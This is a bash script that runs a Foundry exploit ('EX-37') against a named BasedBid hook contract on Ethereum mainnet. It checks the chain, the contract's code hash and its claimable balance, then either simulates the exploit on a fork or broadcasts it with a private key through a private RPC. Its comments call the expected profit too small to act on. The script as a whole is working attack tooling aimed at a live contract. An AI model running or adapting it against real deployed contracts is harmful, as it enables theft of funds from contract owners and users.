#!/usr/bin/env bash
# Guarded runner for EX-37 BasedBid old-hook exploit. DEFAULTS TO DRY-RUN.
# Never put a private key or key-bearing RPC URL in a file. Use env vars only.
set -euo pipefail
cd "$(dirname "$0")"

RPC_URL="${RPC_URL:?export RPC_URL (Ethereum mainnet JSON-RPC)}"
PIN_BLOCK="${PIN_BLOCK:-26682336}"
SENDER_ADDRESS="${SENDER_ADDRESS:-0x000000000000000000000000000000000000BEEF}"
PM="0x000000000004444c5dc75cB358380D2e3dE08A90"
HOOK="0xe4544f99e39B0d120366814F9C84a6BeAb2350CC"
EXPECTED_HOOK_CODEHASH="0x3fc025faafda8a240f1a6c62765bb8f694ba988ac3a80ed7574ec33e711de912"
MODE="${1:---dry-run}"

echo "== EX-37 preflight =="
CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
if [ "$CHAIN_ID" != "1" ]; then echo "ABORT: chain-id=$CHAIN_ID expected 1"; exit 1; fi
CODEHASH="$(cast keccak "$(cast code "$HOOK" --block "$PIN_BLOCK" --rpc-url "$RPC_URL")")"
if [ "${CODEHASH,,}" != "${EXPECTED_HOOK_CODEHASH,,}" ]; then
  echo "ABORT: old hook code hash mismatch: $CODEHASH"; exit 1
fi
CLAIMS="$(cast call "$PM" "balanceOf(address,uint256)(uint256)" "$HOOK" 0 --block "$PIN_BLOCK" --rpc-url "$RPC_URL" | awk '{print $1}')"
echo "chain_id=1 pin_block=$PIN_BLOCK hook=$HOOK code_hash=$CODEHASH"
echo "hook_erc6909_native_claims_wei=$CLAIMS"
if [ "$CLAIMS" -le 1000000000000 ]; then echo "ABORT: claims <= 1e12 wei; not exploitable"; exit 1; fi
echo "expected gross profit ~ $((CLAIMS)) - rounding wei (max ~0.001204 ETH); NO-GO economically (profit below 5 USD); see REPORT.md"

case "$MODE" in
  --dry-run)
    echo "== DRY-RUN (no signing, no broadcast) =="
    forge script script/Exploit.s.sol:ExploitScript \
      --fork-url "$RPC_URL" --fork-block-number "$PIN_BLOCK" --sender "$SENDER_ADDRESS" -vv
    ;;
  --broadcast)
    if [ "${CONFIRM_BROADCAST:-}" != "YES" ]; then echo "ABORT: set CONFIRM_BROADCAST=YES for broadcast"; exit 1; fi
    : "${PRIVATE_KEY:?export PRIVATE_KEY to broadcast}"
    BCAST_RPC="${PRIVATE_RPC_URL:-$RPC_URL}"
    BCAST_CHAIN="$(cast chain-id --rpc-url "$BCAST_RPC")"
    if [ "$BCAST_CHAIN" != "1" ]; then echo "ABORT: broadcast chain-id=$BCAST_CHAIN expected 1"; exit 1; fi
    echo "== BROADCAST via configured private RPC endpoint (env) =="
    forge script script/Exploit.s.sol:ExploitScript \
      --rpc-url "$BCAST_RPC" --broadcast --private-key "$PRIVATE_KEY" -vv
    ;;
  *) echo "usage: ./run.sh [--dry-run|--broadcast]"; exit 1;;
esac
